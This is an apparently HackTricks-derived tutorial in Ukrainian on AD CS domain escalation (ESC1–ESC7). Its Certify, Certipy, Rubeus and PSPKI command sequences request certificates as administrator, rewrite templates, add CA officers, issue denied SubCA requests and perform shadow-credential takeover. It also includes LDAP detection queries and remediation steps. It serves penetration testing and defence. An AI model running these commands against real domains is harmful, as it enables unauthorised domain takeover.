# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Підвищення привілеїв у домені через AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Це стислий виклад розділів про методи підвищення привілеїв із таких публікацій:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Неправильно налаштовані шаблони сертифікатів — ESC1

### <span class="translation-source-anchor" id="explanation"></span>Пояснення

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Пояснення неправильно налаштованих шаблонів сертифікатів — ESC1

- **Корпоративний центр сертифікації надає права на отримання сертифікатів користувачам із низькими привілеями.**
- **Схвалення керівника не потрібне.**
- **Підписи уповноважених осіб не потрібні.**
- **Дескриптори безпеки шаблонів сертифікатів надто дозвільні, тому користувачі з низькими привілеями можуть отримати права на отримання сертифікатів.**
- **Шаблони сертифікатів налаштовано на визначення EKU, які дають змогу проходити автентифікацію:**
  - До них належать ідентифікатори розширеного використання ключа (EKU), як-от Client Authentication (OID 1.3.6.1.5.5.7.3.2), PKINIT Client Authentication (1.3.6.1.5.2.3.4), Smart Card Logon (OID 1.3.6.1.4.1.311.20.2.2), Any Purpose (OID 2.5.29.37.0), або відсутність EKU (SubCA).
- **Шаблон дозволяє заявникам додавати subjectAltName до запиту на підписання сертифіката (CSR):**
  - Active Directory (AD) надає пріоритет subjectAltName (SAN) у сертифікаті під час перевірки ідентичності, якщо він присутній. Це означає, що, зазначивши SAN у CSR, можна запросити сертифікат для видавання себе за будь-якого користувача (наприклад, адміністратора домену). Чи може заявник указати SAN, визначає властивість `mspki-certificate-name-flag` об’єкта шаблону сертифіката в AD. Ця властивість є бітовою маскою, а наявність прапорця `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` дозволяє заявнику вказувати SAN.

> [!CAUTION]
> Ці налаштування вказують на потенційно вразливий шаблон ESC1, а не на готовий шлях для видавання себе за іншого користувача. Перевірте, чи може цільовий суб’єкт отримати сертифікат у центрі сертифікації, який публікує шаблон, чи дозволено отримання сертифікатів у цьому центрі та чи відповідає виданий сертифікат правилам суворого зіставлення SID кінцевої точки автентифікації. Сучасні KDC з установленими виправленнями можуть відхилити запитаний UPN, якщо SID у сертифікаті не збігається із SID цільового суб’єкта; див. [рекомендації Microsoft щодо зіставлення сертифікатів](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Права на отримання сертифікатів, надані групі **Domain Computers**, можуть зробити попередньо створений обліковий запис комп’ютера придатним для отримання сертифіката, навіть якщо початковий користувач не може його отримати. Оцінюйте права облікового запису комп’ютера окремо. Перед поданням запиту перевірте `msPKI-Minimal-Key-Size`: шаблон, що вимагає 4096-бітних ключів RSA, відхилить типовий 2048-бітний ключ клієнта. SID цільового суб’єкта, указаний у запиті, може усунути невідповідність SID лише тоді, коли центр сертифікації та KDC приймають отриманий сертифікат і його зіставлення; ані самі прапорці шаблону, ані сам по собі запис ACE з правом Enroll цього не доводять.

Цю функцію іноді вмикають, щоб продукти або служби розгортання могли динамічно створювати сертифікати HTTPS чи хостів, або через недостатнє розуміння її роботи.

Зазначимо, що створення сертифіката з цим параметром спричиняє появу попередження. Цього не відбувається, якщо дублювати наявний шаблон сертифіката (наприклад, шаблон `WebServer`, у якому ввімкнено `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`), а потім змінити його, додавши OID автентифікації.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Експлуатація

Щоб **знайти вразливі шаблони сертифікатів**, можна виконати:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Щоб **скористатися цією вразливістю для видавання себе за адміністратора**, можна виконати:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Потім ви можете перетворити згенерований **сертифікат у формат `.pfx`** і знову використати його для **автентифікації за допомогою Rubeus або certipy**:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Виконувані файли Windows "Certreq.exe" і "Certutil.exe" можна використовувати для створення PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Перелічити шаблони сертифікатів у схемі конфігурації лісу AD — зокрема ті, що не потребують схвалення або підписів, мають EKU Client Authentication або Smart Card Logon і в яких увімкнено прапорець `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` — можна за допомогою такого LDAP-запиту:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Неправильно налаштовані шаблони сертифікатів — ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Пояснення

Другий сценарій зловживання є варіантом першого:

1. Корпоративний CA надає користувачам із низьким рівнем привілеїв права на отримання сертифікатів.
2. Вимогу схвалення керівником вимкнено.
3. Вимогу авторизованих підписів пропущено.
4. Надмірно дозвільний дескриптор безпеки шаблону сертифіката надає користувачам із низьким рівнем привілеїв права на отримання сертифікатів.
5. **Шаблон сертифіката налаштовано так, щоб він містив EKU Any Purpose або не містив жодного EKU.**

**EKU Any Purpose** дає змогу зловмиснику отримати сертифікат **для будь-якої мети**, зокрема для автентифікації клієнта, автентифікації сервера, підписування коду тощо. Для використання цього сценарію можна застосувати ту саму **техніку, що й для ESC3**.

Сертифікати **без EKU**, які виконують роль сертифікатів підпорядкованого CA, можна використовувати **для будь-якої мети**, а **також для підписування нових сертифікатів**. Отже, використовуючи сертифікат підпорядкованого CA, зловмисник може вказувати довільні EKU або поля в нових сертифікатах.

Однак нові сертифікати, створені для **автентифікації в домені**, не працюватимуть, якщо об’єкт **`NTAuthCertificates`** не довіряє підпорядкованому CA; це налаштування за замовчуванням. Попри це, зловмисник усе одно може створювати **нові сертифікати з будь-яким EKU** і довільними значеннями полів сертифіката. Ними потенційно можна **зловживати** для широкого кола цілей (наприклад, для підписування коду, автентифікації сервера тощо), що може мати значні наслідки для інших застосунків у мережі, як-от SAML, AD FS або IPSec.<sup>[[6]](#references)</sup>

Щоб виявити шаблони, які відповідають цьому сценарію, у схемі конфігурації лісу AD можна виконати такий LDAP-запит:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Неправильно налаштовані шаблони агентів реєстрації - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Пояснення

Цей сценарій подібний до першого й другого, але передбачає **зловживання** **іншим EKU** (Certificate Request Agent) і **двома різними шаблонами** (тому він має два набори вимог).

**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), відомий у документації Microsoft як **Enrollment Agent**, дає суб’єкту змогу **отримати** **сертифікат** **від імені іншого користувача**.

**«Агент реєстрації»** отримує сертифікат за таким **шаблоном** і використовує отриманий **сертифікат для спільного підписання CSR від імені іншого користувача**. Потім він **надсилає** **CSR зі спільним підписом** до CA, запитуючи сертифікат за **шаблоном**, який **дозволяє «реєстрацію від імені іншого користувача»**, а CA відповідає **сертифікатом, що належить «іншому» користувачеві**.<sup>[[6]](#references)</sup>

**Вимоги 1:**

- Корпоративний CA надає користувачам із низькими привілеями права на отримання сертифікатів.
- Вимога схвалення керівником відсутня.
- Немає вимоги щодо авторизованих підписів.
- Дескриптор безпеки шаблону сертифіката має надмірно широкі дозволи й надає користувачам із низькими привілеями права на отримання сертифікатів.
- Шаблон сертифіката містить EKU Certificate Request Agent, що дає змогу запитувати сертифікати за іншими шаблонами від імені інших суб’єктів.

**Вимоги 2:**

- Корпоративний CA надає користувачам із низькими привілеями права на отримання сертифікатів.
- Схвалення керівником обходиться.
- Цільовий шаблон версії 1 може приймати агента реєстрації без новіших детальних засобів керування політиками видачі; для версії 2 або новішої слід перевіряти вимоги політики видачі щодо застосування та авторизовані підписи, а не виключати шаблон лише через його версію.
- EKU, визначений у шаблоні сертифіката, дозволяє автентифікацію в домені.
- На CA не застосовано обмежень для агентів реєстрації.

Цільовий шаблон також має бути опублікований на вибраному CA, дозволяти цільовому обліковому запису отримувати сертифікат і підтримувати передбачене використання для автентифікації в домені. Перевірте обов’язкові атрибути суб’єкта/SAN цього облікового запису; наприклад, шаблон, який формує адресу електронної пошти суб’єкта з AD, не може видати сертифікат для облікового запису без необхідного значення `mail`. Самого сертифіката агента недостатньо для виконання цих вимог цільового шаблону.

### <span class="translation-source-anchor" id="abuse-1"></span>Зловживання

Для зловживання цим сценарієм можна використати [**Certify**](https://github.com/GhostPack/Certify) або [**Certipy**](https://github.com/ly4k/Certipy):<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Корпоративні центри сертифікації (CA) можуть обмежувати **користувачів**, яким дозволено **отримувати** **сертифікат агента реєстрації**, шаблони, за якими **агентам** дозволено реєструвати сертифікати, і **облікові записи**, від імені яких може діяти агент реєстрації. Для цього потрібно відкрити **оснастку** `certsrc.msc`, **клацнути правою кнопкою миші центр сертифікації**, **вибрати «Властивості»**, а потім **перейти** на вкладку «Агенти реєстрації».

Однак слід зазначити, що **стандартне** налаштування CA — «**Не обмежувати агентів реєстрації**». Коли адміністратори вмикають обмеження для агентів реєстрації, вибравши «Обмежувати агентів реєстрації», стандартна конфігурація все одно залишається надзвичайно ліберальною. Вона дозволяє групі **Усі** реєструвати сертифікати за всіма шаблонами від імені будь-кого.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoC для Windows у PowerShell із Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) демонструє ESC1 та ESC2/ESC3 без Certify або Certipy. Його скрипти створюють експортований 2048-бітний ключ RSA за допомогою COM API `X509Enrollment`, формують запит PKCS#10, знаходять перший `pKIEnrollmentService` через LDAP, надсилають запит через `CertificateAuthority.Request`, установлюють відповідь у `Cert:\CurrentUser\My` та експортують PFX, закодований у Base64. Скрипт ESC1 додає вибраний зловмисником UPN SAN (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, значення `0xb`), тоді як скрипти ESC2/ESC3 використовують перший сертифікат для підписання запиту PKCS#7 від імені іншого користувача.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Скрипти виводять Base64-представлення **PFX**, який містить приватний ключ, для безпосереднього використання з Rubeus. Не замінюйте його на `[Convert]::ToBase64String($cert.RawData)`: `RawData` кодує лише відкритий сертифікат і не може підписати запит PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Вразливий контроль доступу до шаблону сертифіката - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Пояснення**

**Дескриптор безпеки** **шаблонів сертифікатів** визначає, які **дозволи** мають конкретні **суб’єкти AD** щодо шаблону.

Якщо **атакувальник** має необхідні **дозволи**, щоб **змінити** **шаблон** і **створити** будь-яку з **придатних для експлуатації помилок конфігурації**, описаних у **попередніх розділах**, це може дати змогу підвищити привілеї.

До важливих дозволів, що застосовуються до шаблонів сертифікатів, належать:<sup>[[6]](#references)</sup>

- **Owner:** Надає неявний контроль над об’єктом, дозволяючи змінювати будь-які атрибути.
- **FullControl:** Надає повний контроль над об’єктом, зокрема можливість змінювати будь-які атрибути.
- **WriteOwner:** Дозволяє змінити власника об’єкта на суб’єкта, якого контролює атакувальник.
- **WriteDacl:** Дозволяє змінювати правила контролю доступу, що потенційно може надати атакувальнику FullControl.
- **WriteProperty:** Дозволяє редагувати будь-які властивості об’єкта.

Також перевірте DACL контейнера `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Відповідний ACE `CreateChild`, область дії якого обмежена [класом `pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), або ACE, що надає повний контроль, може давати змогу створити новий об’єкт шаблону. [Документація Microsoft](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) підтверджує, що цей контейнер містить такі об’єкти шаблонів. Перш ніж робити висновок, що створення можливе, перевірте відповідні ACE із заборонами та успадкування. Саме по собі створення шаблону не призводить до видачі сертифіката: CA має опублікувати шаблон, суб’єкт, який подає запит, повинен мати доступ для реєстрації, а сертифікат має зіставлятися з потрібною ідентичністю в кінцевій точці автентифікації.

### <span class="translation-source-anchor" id="abuse-2"></span>Експлуатація

Щоб виявити суб’єктів із правами на редагування шаблонів та інших об’єктів PKI, виконайте перерахування за допомогою Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Приклад підвищення привілеїв, подібного до попереднього:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 виникає, коли користувач має права на запис до шаблону сертифіката. Цим можна, наприклад, скористатися, щоб перезаписати конфігурацію шаблону сертифіката й зробити його вразливим до ESC1.

Шаблон, який уже дає заявнику змогу вказати суб’єкт, але призначений лише для автентифікації сервера, сам собою не є шаблоном для входу користувача. Маючи дієві права на керування шаблоном, зловмисник може змінити його EKU автентифікації або політики застосування перед запитом сертифіката; [Microsoft пояснює призначення EKU Smartcard Logon для входу в систему](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Перевірте, що CA публікує змінений шаблон, заявник може зареєструватися для отримання сертифіката, вимоги щодо затвердження та підписів виконано, а виданий сертифікат зіставляється з потрібним обліковим записом. Зокрема, [оновлені контролери домену в режимі Full Enforcement](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) відхиляють сертифікати без надійного зіставлення; додавання UPN цільового облікового запису до запиту не дає змоги обійти цю вимогу.

Як видно зі шляху вище, лише `JOHNPC` має ці привілеї, але наш користувач `JOHN` має нове ребро `AddKeyCredentialLink` до `JOHNPC`. Оскільки ця техніка пов’язана із сертифікатами, я також реалізував цю атаку, відому як [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Ось невеликий попередній огляд команди `shadow auto` у Certipy для отримання NT-хешу жертви.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** може перезаписати конфігурацію шаблону сертифіката однією командою. **За замовчуванням** Certipy **перезаписує** конфігурацію так, щоб вона стала **вразливою до ESC1**. Ми також можемо вказати **параметр `-save-old` для збереження старої конфігурації**, що стане в пригоді для **відновлення** конфігурації після нашої атаки.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Вразливий контроль доступу до об’єктів PKI — ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Пояснення

Розгалужена мережа взаємопов’язаних відносин на основі ACL, яка охоплює низку об’єктів, окрім шаблонів сертифікатів і центру сертифікації, може впливати на безпеку всієї системи AD CS. До таких об’єктів, здатних істотно впливати на безпеку, належать:

- Об’єкт комп’ютера AD сервера CA, який може бути скомпрометований за допомогою таких механізмів, як S4U2Self або S4U2Proxy.
- Сервер RPC/DCOM сервера CA.
- Будь-який дочірній об’єкт або контейнер AD у межах шляху до контейнера `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Цей шлях охоплює, зокрема, контейнер Certificate Templates, контейнер Certification Authorities, об’єкт NTAuthCertificates і контейнер Enrollment Services.

Безпека системи PKI може бути порушена, якщо зловмисник із низькими привілеями отримає контроль над будь-яким із цих критично важливих компонентів.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="editf_attributesubjectaltname2---esc6"></span>EDITF_ATTRIBUTESUBJECTALTNAME2 — ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Пояснення

Тема, розглянута в [**публікації CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage), також стосується наслідків використання прапорця **`EDITF_ATTRIBUTESUBJECTALTNAME2`**, як їх описує Microsoft. Якщо цей параметр увімкнено в центрі сертифікації (CA), він дозволяє включати **значення, визначені користувачем**, до **альтернативного імені суб’єкта** для **будь-якого запиту**, зокрема запитів, сформованих на основі Active Directory®. Відповідно, це дає **зловмиснику** змогу реєструвати сертифікат через **будь-який шаблон**, налаштований для **автентифікації** в домені, — зокрема через шаблони, доступні для реєстрації **непривілейованими** користувачами, як-от стандартний шаблон User. У результаті зловмисник може отримати сертифікат, який дасть йому змогу автентифікуватися як адміністратор домену або **будь-який інший активний суб’єкт** у домені.<sup>[[9]](#references)</sup>

**Примітка**: Спосіб додавання **альтернативних імен** до запиту на підписання сертифіката (CSR) за допомогою аргументу `-attrib "SAN:"` у `certreq.exe` (так званих «пар імені та значення») **відрізняється** від стратегії використання SAN в ESC1. У цьому випадку відмінність полягає в тому, **як саме містяться відомості про обліковий запис**: в атрибуті сертифіката, а не в розширенні.

### <span class="translation-source-anchor" id="abuse-3"></span>Зловживання

Щоб перевірити, чи ввімкнено цей параметр, організації можуть скористатися наведеною нижче командою з `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Ця операція, по суті, використовує **віддалений доступ до реєстру**, тому альтернативним підходом може бути:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Інструменти на кшталт [**Certify**](https://github.com/GhostPack/Certify) та [**Certipy**](https://github.com/ly4k/Certipy) здатні виявляти цю помилкову конфігурацію та використовувати її:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Щоб змінити ці налаштування, за наявності **прав адміністратора домену** або еквівалентних прав можна виконати таку команду з будь-якої робочої станції:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Щоб вимкнути цю конфігурацію у вашому середовищі, прапорець можна видалити за допомогою:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Після оновлень безпеки за травень 2022 року нововидані **сертифікати** міститимуть **розширення безпеки**, до якого входить **властивість запитувача `objectSid`**. Для ESC1 цей SID визначається на основі зазначеного SAN. Однак для **ESC6** SID відповідає **властивості запитувача `objectSid`**, а не SAN.\
> Для експлуатації ESC6 необхідно, щоб система була вразливою до ESC10 (слабке зіставлення сертифікатів), за якого **SAN має пріоритет над новим розширенням безпеки**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Вразливий контроль доступу до центру сертифікації — ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Атака 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Пояснення

Контроль доступу до центру сертифікації здійснюється за допомогою набору дозволів, які визначають дії CA. Ці дозволи можна переглянути, відкривши `certsrv.msc`, клацнувши правою кнопкою миші CA, вибравши властивості й перейшовши на вкладку «Безпека». Крім того, дозволи можна перелічити за допомогою модуля PSPKI такими командами, як:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Це дає змогу зрозуміти основні права, а саме **`ManageCA`** та **`ManageCertificates`**, які відповідають ролям «адміністратор CA» і «менеджер сертифікатів» відповідно.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Зловживання

Наявність прав **`ManageCA`** щодо центру сертифікації дає змогу віддалено змінювати його налаштування за допомогою PSPKI. Зокрема, можна перемкнути прапорець **`EDITF_ATTRIBUTESUBJECTALTNAME2`**, щоб дозволити вказувати SAN у будь-якому шаблоні, що є критично важливим для підвищення привілеїв у домені.

Цей процес можна спростити за допомогою командлета **Enable-PolicyModuleFlag** із PSPKI, який дає змогу вносити зміни без безпосередньої взаємодії з графічним інтерфейсом.

Наявність прав **`ManageCertificates`** дає змогу схвалювати запити, що очікують на розгляд, фактично обходячи захисний механізм «схвалення менеджером сертифікатів CA».

Поєднання модулів **Certify** і **PSPKI** можна використати для запиту, схвалення та завантаження сертифіката:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Атака 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Пояснення

> [!WARNING]
> У **попередній атаці** дозволи **`Manage CA`** використовувалися, щоб **увімкнути** прапорець **EDITF_ATTRIBUTESUBJECTALTNAME2** для проведення **атаки ESC6**, але це не матиме жодного ефекту, доки службу CA (`CertSvc`) не буде перезапущено. Якщо користувач має право доступу `Manage CA`, йому також дозволено **перезапускати службу**. Однак це **не означає, що користувач може перезапустити службу віддалено**. Крім того, E**SC6 може не працювати одразу** в більшості середовищ з установленими виправленнями через оновлення безпеки від травня 2022 року.

Тому тут наведено іншу атаку.

Передумови:

- Лише дозвіл **`ManageCA`**
- Дозвіл **`Manage Certificates`** (можна надати через **`ManageCA`**)
- Шаблон сертифіката **`SubCA`** має бути **увімкнений** (його можна увімкнути через **`ManageCA`**)

Метод ґрунтується на тому, що користувачі з правами доступу `Manage CA` _та_ `Manage Certificates` можуть **видавати сертифікати за відхиленими запитами**. Шаблон сертифіката **`SubCA`** є **вразливим до ESC1**, але зареєструватися за цим шаблоном можуть **лише адміністратори**. Отже, **користувач** може **подати запит** на реєстрацію за шаблоном **`SubCA`** — цей запит буде **відхилено**, — але **згодом менеджер може видати сертифікат за ним**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Експлуатація

Ви можете **надати собі право доступу `Manage Certificates`**, додавши свого користувача як нового уповноваженого.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Шаблон **`SubCA`** можна **увімкнути на CA** за допомогою параметра `-enable-template`. За замовчуванням шаблон `SubCA` увімкнено.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Якщо ми виконали передумови для цієї атаки, можемо почати із **запиту сертифіката на основі шаблону `SubCA`**.

**Цей запит буде відхиле**но, але ми збережемо приватний ключ і запишемо ідентифікатор запиту.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Маючи **`Manage CA` і `Manage Certificates`**, ми можемо **видати сертифікат за відхиленим** запитом за допомогою команди `ca` і параметра `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

І нарешті, ми можемо **отримати виданий сертифікат** за допомогою команди `req` і параметра `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Атака 3 – зловживання розширенням Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Пояснення

На додачу до класичних способів зловживання ESC7 (увімкнення атрибутів EDITF або схвалення запитів, що очікують на розгляд), **Certify 2.0** виявив цілком новий примітив, для якого достатньо лише ролі *Manage Certificates* (також відомої як **Certificate Manager / Officer**) на корпоративному центрі сертифікації (Enterprise CA).<sup>[[3]](#references)</sup>

Метод RPC `ICertAdmin::SetExtension` може викликати будь-який суб’єкт, що має право *Manage Certificates*.  Хоча традиційно легітимні центри сертифікації використовували цей метод для оновлення розширень у запитах, що **очікують на розгляд**, зловмисник може скористатися ним, щоб **додати до запиту, який очікує на схвалення, *нестандартне* розширення сертифіката** (наприклад, власний OID *політики видачі сертифікатів*, як-от `1.1.1.1`).

Оскільки цільовий шаблон **не визначає значення за замовчуванням для цього розширення**, центр сертифікації НЕ перезапише значення, задане зловмисником, коли запит зрештою буде схвалено й сертифікат видано.  Отже, отриманий сертифікат міститиме розширення, вибране зловмисником, яке може:

* Задовольняти вимоги інших вразливих шаблонів до політики застосування / політики видачі сертифікатів (що призводить до підвищення привілеїв).
* Додавати інші EKU або політики, завдяки яким сторонні системи надаватимуть сертифікату неочікуваний рівень довіри.

Коротко кажучи, право *Manage Certificates*, яке раніше вважали «менш потужною» половиною ESC7, тепер можна використати для повного підвищення привілеїв або тривалого збереження доступу, не змінюючи конфігурації центру сертифікації та не потребуючи більш обмежувального права *Manage CA*.

